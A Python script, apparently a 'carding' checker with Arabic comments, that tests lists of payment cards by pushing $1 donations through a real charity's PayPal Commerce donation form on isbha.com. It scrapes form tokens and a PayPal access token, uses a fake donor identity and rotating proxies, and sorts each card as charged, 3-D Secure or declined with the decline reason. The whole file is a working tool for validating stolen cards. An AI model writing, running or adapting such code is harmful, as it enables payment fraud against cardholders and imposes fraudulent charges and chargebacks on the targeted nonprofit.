"""paypal_engine.py — بوابة PayPal $1 (isbha.com).
نسخة مُصححة: تعتمد على رد PayPal confirm-payment-source الحقيقي.
"""
import asyncio
import base64
import re
import time

import requests
import urllib3

try:
    from requests_toolbelt.multipart.encoder import MultipartEncoder
    HAS_MULTIPART = True
except ImportError:
    HAS_MULTIPART = False

try:
    from user_agent import generate_user_agent
    HAS_UA = True
except ImportError:
    HAS_UA = False

urllib3.disable_warnings()

SITE = "isbha.com"
GATE_NAME = "PayPal Commerce $1"

PAYPAL_ERRORS = {
    "DO_NOT_HONOR": "Do not honor",
    "ACCOUNT_CLOSED": "الحساب مغلق",
    "PAYER_ACCOUNT_LOCKED_OR_CLOSED": "الحساب مغلق",
    "LOST_OR_STOLEN": "بطاقة مفقودة/مسروقة",
    "CVV2_FAILURE": "CVV خاطئ",
    "SUSPECTED_FRAUD": "اشتباه احتيال",
    "INVALID_ACCOUNT": "حساب غير صالح",
    "REATTEMPT_NOT_PERMITTED": "إعادة المحاولة غير مسموحة",
    "ACCOUNT_BLOCKED_BY_ISSUER": "محظور من البنك",
    "ORDER_NOT_APPROVED": "الطلب غير معتمد",
    "PICKUP_CARD_SPECIAL_CONDITIONS": "بطاقة مسحوبة",
    "PAYER_CANNOT_PAY": "الدافع لا يمكنه الدفع",
    "INSUFFICIENT_FUNDS": "رصيد غير كافٍ",
    "GENERIC_DECLINE": "مرفوضة",
    "COMPLIANCE_VIOLATION": "انتهاك الامتثال",
    "TRANSACTION_NOT_PERMITTED": "العملية غير مسموحة",
    "PAYMENT_DENIED": "الدفع مرفوض",
    "INVALID_TRANSACTION": "عملية غير صالحة",
    "RESTRICTED_OR_INACTIVE_ACCOUNT": "حساب مقيد/غير نشط",
    "SECURITY_VIOLATION": "انتهاك أمني",
    "DECLINED_DUE_TO_UPDATED_ACCOUNT": "مرفوض (حساب محدّث)",
    "INVALID_OR_RESTRICTED_CARD": "بطاقة غير صالحة",
    "EXPIRED_CARD": "بطاقة منتهية",
    "CRYPTOGRAPHIC_FAILURE": "فشل تشفير",
    "TRANSACTION_CANNOT_BE_COMPLETED": "لا يمكن إكمال العملية",
    "DECLINED_PLEASE_RETRY": "مرفوض - حاول لاحقاً",
    "TX_ATTEMPTS_EXCEED_LIMIT": "تجاوز الحد",
}


def _gen_ua():
    if HAS_UA:
        try:
            return generate_user_agent()
        except Exception:
            pass
    return ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36")


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


def _classify_paypal(text: str, json_data: dict) -> tuple:
    """يصنف رد PayPal confirm-payment-source.
    يرجع (status, message, code)
    """
    status_field = ""
    if isinstance(json_data, dict):
        status_field = (json_data.get("status") or "").upper()

    # 1) نجاح حقيقي
    if status_field in ("COMPLETED", "APPROVED", "CAPTURED"):
        return "CHARGED", "Payment Successful", status_field

    # 2) 3DS
    if status_field in ("PAYER_ACTION_REQUIRED", "REQUIRES_ACTION"):
        return "3DS", "3D Secure required", status_field

    # 3) Declined
    if status_field == "DECLINED":
        details = (json_data.get("details") or []) if isinstance(json_data, dict) else []
        issue = ""
        if details and isinstance(details[0], dict):
            issue = details[0].get("issue") or details[0].get("description") or ""
        ar = PAYPAL_ERRORS.get(issue.upper(), issue or "Declined")
        return "DECLINED", ar, issue or "DECLINED"

    # 4) بحث في النص عن كود خطأ
    for code, ar in PAYPAL_ERRORS.items():
        if code in text:
            return "DECLINED", ar, code

    # 5) رسائل شائعة
    lower = text.lower()
    if "instrument_declined" in lower:
        return "DECLINED", "INSTRUMENT_DECLINED", "INSTRUMENT_DECLINED"
    if "insufficient_funds" in lower:
        return "DECLINED", "رصيد غير كافٍ", "INSUFFICIENT_FUNDS"
    if "cvv" in lower:
        return "DECLINED", "CVV خاطئ", "CVV"
    if "expired" in lower:
        return "DECLINED", "بطاقة منتهية", "EXPIRED"
    if "invalid" in lower:
        return "DECLINED", "غير صالحة", "INVALID"

    # 6) رسالة من JSON
    if isinstance(json_data, dict):
        msg = json_data.get("message") or ""
        if msg:
            return "DECLINED", str(msg)[:80], "DECLINED"

    return "DECLINED", "DECLINED", "DECLINED"


class PayPalChecker:
    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._sync_check, cc, mm, yy, cvv, proxy, log),
                timeout=120.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (120s)",
                "price": None,
                "order": None,
                "elapsed": 120,
                "proxy": proxy or "direct",
                "site": SITE,
            }

    def _sync_check(self, cc, mm, yy, cvv, proxy, log):
        t0 = time.time()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": "$1.00",
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": SITE,
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        if not HAS_MULTIPART:
            result["message"] = "مكتبة requests_toolbelt مفقودة"
            result["elapsed"] = int(time.time() - t0)
            return result

        if len(yy) == 2:
            yy_short = yy
        else:
            yy_short = yy[2:] if yy.startswith("20") else yy[-2:]

        user = _gen_ua()
        r = requests.Session()
        r.verify = False
        if proxy:
            if proxy.startswith("http://") or proxy.startswith("https://"):
                r.proxies = {"http": proxy, "https": proxy}
            elif proxy.count(":") == 3:
                ip, port, u, p = proxy.split(":")
                purl = f"http://{u}:{p}@{ip}:{port}"
                r.proxies = {"http": purl, "https": purl}
            else:
                r.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}

        try:
            # 1) صفحة التبرع
            headers = {"user-agent": user}
            resp = r.get(f"https://{SITE}/donations/support-isbha/",
                         cookies=r.cookies, headers=headers,
                         timeout=20, verify=False)

            try:
                id_form1 = re.search(
                    r'name="give-form-id-prefix" value="(.*?)"', resp.text).group(1)
                id_form2 = re.search(
                    r'name="give-form-id" value="(.*?)"', resp.text).group(1)
                nonec = re.search(
                    r'name="give-form-hash" value="(.*?)"', resp.text).group(1)
                enc = re.search(r'"data-client-token":"(.*?)"', resp.text).group(1)
            except AttributeError:
                result["message"] = "فشل استخراج tokens من الصفحة"
                result["elapsed"] = int(time.time() - t0)
                return result

            try:
                dec = base64.b64decode(enc).decode("utf-8")
                au = re.search(r'"accessToken":"(.*?)"', dec).group(1)
            except Exception:
                result["message"] = "فشل فك access token"
                result["elapsed"] = int(time.time() - t0)
                return result

            # 2) give_process_donation
            headers = {
                "origin": f"https://{SITE}",
                "referer": f"https://{SITE}/donations/support-isbha/",
                "user-agent": user,
                "x-requested-with": "XMLHttpRequest",
            }
            data = {
                "give-honeypot": "",
                "give-form-id-prefix": id_form1,
                "give-form-id": id_form2,
                "give-form-title": "",
                "give-current-url": f"https://{SITE}/donations/support-isbha/",
                "give-form-url": f"https://{SITE}/donations/support-isbha/",
                "give-form-minimum": "1.00",
                "give-form-maximum": "999999.99",
                "give-form-hash": nonec,
                "give-price-id": "3",
                "give-recurring-logged-in-only": "",
                "give-logged-in-only": "1",
                "_give_is_donation_recurring": "0",
                "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
                "give-amount": "1.00",
                "give_stripe_payment_method": "",
                "payment-mode": "paypal-commerce",
                "give_first": "John",
                "give_last": "Doe",
                "give_email": "john@doe.com",
                "card_name": "John Doe",
                "card_exp_month": "",
                "card_exp_year": "",
                "give_action": "purchase",
                "give-gateway": "paypal-commerce",
                "action": "give_process_donation",
                "give_ajax": "true",
            }
            r.post(f"https://{SITE}/wp-admin/admin-ajax.php",
                   cookies=r.cookies, headers=headers, data=data,
                   timeout=20, verify=False)

            # 3) إنشاء order
            mp_data = MultipartEncoder({
                "give-honeypot": (None, ""),
                "give-form-id-prefix": (None, id_form1),
                "give-form-id": (None, id_form2),
                "give-form-title": (None, ""),
                "give-current-url": (None, f"https://{SITE}/donations/support-isbha/"),
                "give-form-url": (None, f"https://{SITE}/donations/support-isbha/"),
                "give-form-minimum": (None, "1.00"),
                "give-form-maximum": (None, "999999.99"),
                "give-form-hash": (None, nonec),
                "give-price-id": (None, "3"),
                "give-recurring-logged-in-only": (None, ""),
                "give-logged-in-only": (None, "1"),
                "_give_is_donation_recurring": (None, "0"),
                "give_recurring_donation_details": (None, '{"give_recurring_option":"yes_donor"}'),
                "give-amount": (None, "1.00"),
                "give_stripe_payment_method": (None, ""),
                "payment-mode": (None, "paypal-commerce"),
                "give_first": (None, "John"),
                "give_last": (None, "Doe"),
                "give_email": (None, "john@doe.com"),
                "card_name": (None, "John Doe"),
                "card_exp_month": (None, ""),
                "card_exp_year": (None, ""),
                "give-gateway": (None, "paypal-commerce"),
            })
            headers = {
                "content-type": mp_data.content_type,
                "origin": f"https://{SITE}",
                "referer": f"https://{SITE}/donations/support-isbha/",
                "user-agent": user,
            }
            r_create = r.post(
                f"https://{SITE}/wp-admin/admin-ajax.php",
                params={"action": "give_paypal_commerce_create_order"},
                cookies=r.cookies, headers=headers, data=mp_data,
                timeout=20, verify=False)

            try:
                tok = r_create.json()["data"]["id"]
            except (KeyError, ValueError):
                result["message"] = "فشل إنشاء PayPal order"
                result["elapsed"] = int(time.time() - t0)
                return result
            _log(f"pp order: {tok}")

            # 4) ✅ هذا هو الفحص الحقيقي: PayPal confirm-payment-source
            headers = {
                "authority": "cors.api.paypal.com",
                "accept": "*/*",
                "authorization": f"Bearer {au}",
                "braintree-sdk-version": "3.32.0-payments-sdk-dev",
                "content-type": "application/json",
                "origin": "https://assets.braintreegateway.com",
                "paypal-client-metadata-id": "7d9928a1f3f1fbc240cfd71a3eefe835",
                "referer": "https://assets.braintreegateway.com/",
                "user-agent": user,
            }
            json_data = {
                "payment_source": {
                    "card": {
                        "number": cc,
                        "expiry": f"20{yy_short}-{mm}",
                        "security_code": cvv,
                        "attributes": {
                            "verification": {"method": "SCA_WHEN_REQUIRED"},
                        },
                    },
                },
                "application_context": {"vault": False},
            }
            r_confirm = r.post(
                f"https://cors.api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source",
                headers=headers, json=json_data,
                timeout=30, verify=False)

            try:
                confirm_json = r_confirm.json()
            except Exception:
                confirm_json = {}
            confirm_text = r_confirm.text or ""
            _log(f"confirm: {confirm_text[:300]}")

            # 5) التصنيف (يعتمد على رد PayPal)
            status, message, code = _classify_paypal(confirm_text, confirm_json)
            result["status"] = status
            result["message"] = message
            if status == "CHARGED":
                result["order"] = confirm_json.get("id") or tok

            result["elapsed"] = int(time.time() - t0)
            return result

        except requests.Timeout:
            result["message"] = "مهلة"
        except requests.ConnectionError:
            result["message"] = "فشل الاتصال"
        except requests.ProxyError:
            result["message"] = "خطأ بروكسي"
        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}"

        result["elapsed"] = int(time.time() - t0)
        return result
